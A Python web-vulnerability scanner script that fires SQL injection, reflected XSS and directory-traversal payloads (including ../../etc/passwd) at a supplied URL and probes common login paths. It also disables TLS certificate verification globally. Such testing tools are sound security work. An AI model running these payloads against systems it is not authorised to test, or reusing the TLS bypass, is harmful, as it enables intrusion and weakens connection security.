#!/usr/bin/env python3
"""
Attack Simulator - Ethical hacking payload tests: SQLi, XSS, Dir Traversal, Brute Force simulation.
"""
import sys
import json
import re
import ssl
from urllib.parse import urljoin, urlparse, quote
import urllib.request
import urllib.error

ssl._create_default_https_context = ssl._create_unverified_context

SQL_PAYLOADS = ["' OR '1'='1", "' OR 1=1 --", "1' OR '1'='1", "admin'--", "1; SELECT * FROM users --"]
XSS_PAYLOADS = ['<script>alert("XSS")</script>', '<img src=x onerror=alert(1)>', '"><script>alert(1)</script>']
DIR_PAYLOADS = ['../../etc/passwd', '..%2F..%2Fetc%2Fpasswd', '....//....//etc/passwd']
SQL_ERROR_PATTERNS = [
    r"SQL syntax|mysql_|valid MySQL|PostgreSQL.*ERROR|ORA-\d+|SQLite|ODBC|quotation mark"
]

def do_request(url, timeout=8):
    try:
        req = urllib.request.Request(url, headers={'User-Agent': 'SecurityScanner/1.0'})
        with urllib.request.urlopen(req, timeout=timeout) as r:
            return r.read().decode('utf-8', errors='ignore'), r.getcode()
    except Exception as e:
        return str(e), 0

def test_sqli(url):
    results = []
    test_url = url + ("&" if "?" in url else "?") + "id="
    for payload in SQL_PAYLOADS[:3]:
        test = test_url + quote(payload)
        body, code = do_request(test)
        matched = next((p for p in SQL_ERROR_PATTERNS if re.search(p, body, re.I)), None)
        success = matched is not None
        results.append({
            "attackType": "SQL Injection",
            "success": success,
            "payload": payload,
            "payloadsTested": SQL_PAYLOADS[:3],
            "response": body[:300] if success else "No SQL error reflected in response",
            "responsePreview": body[:150] if body else "No response",
            "httpStatus": code,
            "injectionPoint": "URL query parameter (id)",
            "methodology": "Injected SQL payloads into id parameter. Checked server response for database error messages (MySQL, PostgreSQL, Oracle, SQLite patterns). Error disclosure indicates vulnerable SQL concatenation.",
            "severity": "High" if success else "N/A",
            "cwe": "CWE-89"
        })
        if success:
            break
    if not results:
        results = [{"attackType": "SQL Injection", "success": False, "payload": "N/A", "payloadsTested": SQL_PAYLOADS[:3], "response": "Request failed", "methodology": "Injected SQL payloads into id parameter. No database error patterns detected.", "injectionPoint": "URL query (id)", "httpStatus": 0, "severity": "N/A"}]
    return results

def test_xss(url):
    results = []
    test_url = url + ("&" if "?" in url else "?") + "q="
    for payload in XSS_PAYLOADS[:2]:
        test = test_url + quote(payload)
        body, code = do_request(test)
        reflected = payload in body or '<script>' in body or 'onerror=' in body
        results.append({
            "attackType": "XSS",
            "success": reflected,
            "payload": payload,
            "payloadsTested": XSS_PAYLOADS[:2],
            "response": "Payload reflected without sanitization - Reflected XSS possible" if reflected else "Payload not reflected or sanitized",
            "responsePreview": body[:150] if body else "No response",
            "httpStatus": code,
            "injectionPoint": "URL query parameter (q)",
            "methodology": "Injected script tags and event handlers (onerror) into q parameter. If payload appears unchanged in HTML response, the site reflects user input without encoding (Reflected XSS).",
            "severity": "High" if reflected else "N/A",
            "cwe": "CWE-79"
        })
        if reflected:
            break
    if not results:
        results = [{"attackType": "XSS", "success": False, "payload": "N/A", "payloadsTested": XSS_PAYLOADS, "response": "Request failed", "methodology": "Injected XSS payloads. No reflection detected.", "injectionPoint": "URL query (q)", "httpStatus": 0, "severity": "N/A"}]
    return results

def test_dir_traversal(url):
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    results = []
    for p in DIR_PAYLOADS[:2]:
        u = base + f"/?file={quote(p)}"
        body, code = do_request(u)
        success = bool(re.search(r'root:.*:0:0', body) or '/bin/' in body or 'etc/passwd' in body.lower())
        results.append({
            "attackType": "Directory Traversal",
            "success": success,
            "payload": p,
            "payloadsTested": DIR_PAYLOADS[:2],
            "response": "Sensitive file content (e.g. /etc/passwd) exposed" if success else "Path blocked or file not accessible",
            "responsePreview": body[:150] if body and success else ("Blocked" if not success else "No response"),
            "httpStatus": code,
            "injectionPoint": "URL query parameter (file) - common in file inclusion endpoints",
            "methodology": "Tested path traversal payloads (../) in file parameter. If server returns /etc/passwd or similar system file content, it does not validate/sanitize file paths (LFI/Path Traversal).",
            "severity": "High" if success else "N/A",
            "cwe": "CWE-22"
        })
        if success:
            break
    if not results:
        results = [{"attackType": "Directory Traversal", "success": False, "payload": "N/A", "payloadsTested": DIR_PAYLOADS, "response": "No traversal possible", "methodology": "Path traversal payloads tested. Server blocked or validated paths.", "injectionPoint": "file parameter", "httpStatus": 0, "severity": "N/A"}]
    return results

def simulate_bruteforce(url):
    login_paths = ['/login', '/admin', '/signin', '/signin.html', '/admin/login']
    parsed = urlparse(url)
    base = f"{parsed.scheme}://{parsed.netloc}"
    for lp in login_paths:
        u = urljoin(base, lp)
        body, code = do_request(u)
        if code and 'password' in body.lower() and ('login' in body.lower() or 'signin' in body.lower() or 'form' in body.lower()):
            return [{
                "attackType": "Brute Force Simulation",
                "success": True,
                "payload": "Simulation only - no actual brute force",
                "payloadsTested": ["Tested common login paths: /login, /admin, /signin"],
                "response": f"Login form detected at {lp}. Actual brute force not executed (ethical limit).",
                "responsePreview": f"Form with password field found at {lp}",
                "httpStatus": code,
                "injectionPoint": f"Login endpoint: {lp}",
                "methodology": "Scanned common login paths for password forms. Brute force would attempt credentials like admin:admin, root:root. We only detect forms; no credential guessing is performed.",
                "severity": "Medium",
                "cwe": "CWE-307"
            }]
    return [{
        "attackType": "Brute Force Simulation",
        "success": False,
        "payload": "N/A",
        "payloadsTested": ["/login", "/admin", "/signin"],
        "response": "No login form found on common paths",
        "responsePreview": "No password form detected",
        "httpStatus": 0,
        "injectionPoint": "Scanned /login, /admin, /signin",
        "methodology": "Checked common login URLs for password input fields. No brute force was performed.",
        "severity": "N/A",
        "cwe": "CWE-307"
    }]

def main():
    url = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:3000"
    all_results = []
    all_results.extend(test_sqli(url))
    all_results.extend(test_xss(url))
    all_results.extend(test_dir_traversal(url))
    all_results.extend(simulate_bruteforce(url))
    print(json.dumps({"attack_results": all_results}))

if __name__ == "__main__":
    main()
